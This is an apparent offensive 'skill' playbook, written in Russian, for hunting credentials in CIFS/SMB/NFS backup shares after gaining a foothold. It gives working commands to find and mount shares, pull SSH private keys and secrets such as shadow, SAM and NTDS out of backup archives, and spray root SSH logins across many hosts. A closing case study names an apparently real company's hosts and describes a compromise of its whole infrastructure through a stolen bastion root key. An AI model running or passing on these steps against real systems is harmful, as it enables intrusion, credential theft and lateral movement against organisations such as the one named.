---
name: "backup-share-credential-hunt"
description: "Охота за привилегированными ключами и креденшелами в бэкап-шарах (CIFS/SMB/NFS) и файловых хранилищах: обнаружение шары (/etc/fstab, /proc/mounts, mount, df), подключение CIFS (username=..., noperm), перебор…"
---
# Бэкап-шары и файловые хранилища → SSH-ключи → key-trust

> Кейс ATB: на Jenkins-сервере найден CIFS-маунт `//bkp-atman.atbmarket.com/BACKUP` → внутри ежедневный
> бэкап bastion → `root.tar.gz` → `root/.ssh/id_rsa_root` — приватный SSH-ключ админа всей сети, открывающий
> GitLab/Jenkins/Harbor/CI-CD/мониторинг.

## Оглавление

1. [Обнаружение шары на хосте](#1-обнаружение-шары-на-хосте)
2. [Подключение CIFS/NFS](#2-подключение-cifsnfs)
3. [Перебор бэкапов](#3-перебор-бэкапов)
4. [Извлечение ключей из архивов](#4-извлечение-ключей-из-архивов)
5. [Маппинг key-trust](#5-маппинг-key-trust)
6. [Кейс: ATB bastion backup](#6-кейс-atb-bastion-backup)

---

## 1. Обнаружение шары на хосте

После foothold на любом Linux-хосте — смотри, что уже примонтировано (готовые ключи/креды в fstab):

```
cat /etc/fstab
cat /proc/mounts | grep -Ei 'cifs|nfs|smb'
mount | grep -Ei 'cifs|nfs'
df -h
# → //bkp-atman.atbmarket.com/BACKUP /mnt/BACKUP cifs rw,relatime,vers=3.0,username=be,domain=ATBMARKET,noperm
```

Паттерны имён: `backup`, `bkp`, `backups`, `dump`, `archive`, `nas`, `storage`, `share`. Хосты `bkp-*`,
`backup-*`, `nas-*`, `storage-*`. Маунт с `noperm`/`rw` = свободная запись/чтение без ограничений.

## 2. Подключение CIFS/NFS

```
# CIFS (если шара не примонтирована, но известен адрес/креды)
mount -t cifs //HOST/SHARE /mnt/x -o username=be,domain=ATBMARKET,noperm
mount -t cifs //HOST/SHARE /mnt/x -o username=user,password=pass,vers=3.0
smbclient //HOST/SHARE -U user   # листинг без mount
smbclient //HOST/SHARE -U user -c 'ls; recurse; prompt; mget *'

# NFS
showmount -e HOST                  # экспорты
mount -t nfs HOST:/export /mnt/x
# no_root_squash → запись файлов от root (см. post-exploit-linux)
```

Если креды неизвестны — попробуй guest/аноним (`-U guest`, `-N`), и те, что уже нашёл на хосте (в истории
shell, конфигах, env).

## 3. Перебор бэкапов

```
# Найти архивы и дампы
find /mnt -maxdepth 3 -type f \( -name '*.tar.gz' -o -name '*.tgz' -o -name '*.tar' \
  -o -name '*.zip' -o -name '*.7z' -o -name '*.bak' -o -name '*.sql' -o -name '*.dump' \) 2>/dev/null
ls -laR /mnt/BACKUP | head -100

# Имена, которые ведут к ключам: root.tar.gz, home.tar.gz, etc.tar.gz, authorized_keys, id_rsa, .ssh
```

## 4. Извлечение ключей из архивов

```
# Листинг архива без распаковки (быстро найти .ssh)
tar -tzf root.tar.gz | grep -E '\.ssh/(id_rsa|authorized_keys|id_ed25519|config)|\.pem|\.key'
tar -tzf home.tar.gz | grep -E '\.ssh/'

# Распаковать только нужные файлы
tar -xzf root.tar.gz root/.ssh/id_rsa_root
tar -xzf root.tar.gz root/.ssh/authorized_keys   # → куда этот ключ разрешён (key-trust!)

# Из zip
unzip -l backup.zip | grep -Ei 'ssh|id_rsa|key|pem'
unzip backup.zip 'root/.ssh/id_rsa*'

# Проверить права и формат ключа
chmod 600 id_rsa_root
head -1 id_rsa_root   # -----BEGIN OPENSSH PRIVATE KEY----- / RSA PRIVATE KEY
```

Дополнительно в бэкапах искать: `config_override`, `.env`, `web.config`, `shadow`, `sam`, `NTDS`, `kubeconfig`,
`gitlab-secrets.json`, `.pem/.key/.crt` сертификаты, `known_hosts` (карта сети).

## 5. Маппинг key-trust

`authorized_keys` из бэкапа показывает, куда этот ключ уже разрешён — строим карту доверия:

```
# authorized_keys в архиве = список хостов, куда зайдёт этот id_rsa
# known_hosts = список хостов, с которыми когда-то соединялись (карта внутренней сети)

# Перебор хостов одним ключом
for h in $(cat hosts.txt); do
  ssh -i id_rsa_root -o StrictHostKeyChecking=no -o ConnectTimeout=5 root@$h 'id' && echo "OK $h"
done
```

Паттерн: один бэкапный/деплой-ключ открывает десятки хостов (backup-сервер доверяет всем). Ключ
`bastion`/`root` из бэкапа часто = ключ администратора всей инфраструктуры.

## 6. Кейс: ATB bastion backup

```
# 1. На Jenkins-сервере (доступ через ZBXD system.run) найден маунт:
#    //bkp-atman.atbmarket.com/BACKUP /mnt/BACKUP cifs rw,vers=3.0,username=be,domain=ATBMARKET,noperm

# 2. Внутри — ежедневный бэкап bastion-main-p01
tar -tzf /mnt/BACKUP/root.tar.gz | grep '.ssh/'
tar -xzf root.tar.gz root/.ssh/id_rsa_root

# 3. Ключ открывает root на всём:
ssh -i id_rsa_root root@gitlab-p01.atbmarket.com      # 524 репозитория
ssh -i id_rsa_root root@jenkins.atbmarket.com
ssh -i id_rsa_root root@sh-harb-p01                   # Harbor
# + mobapp-cicd-01, zb-app-p01
```
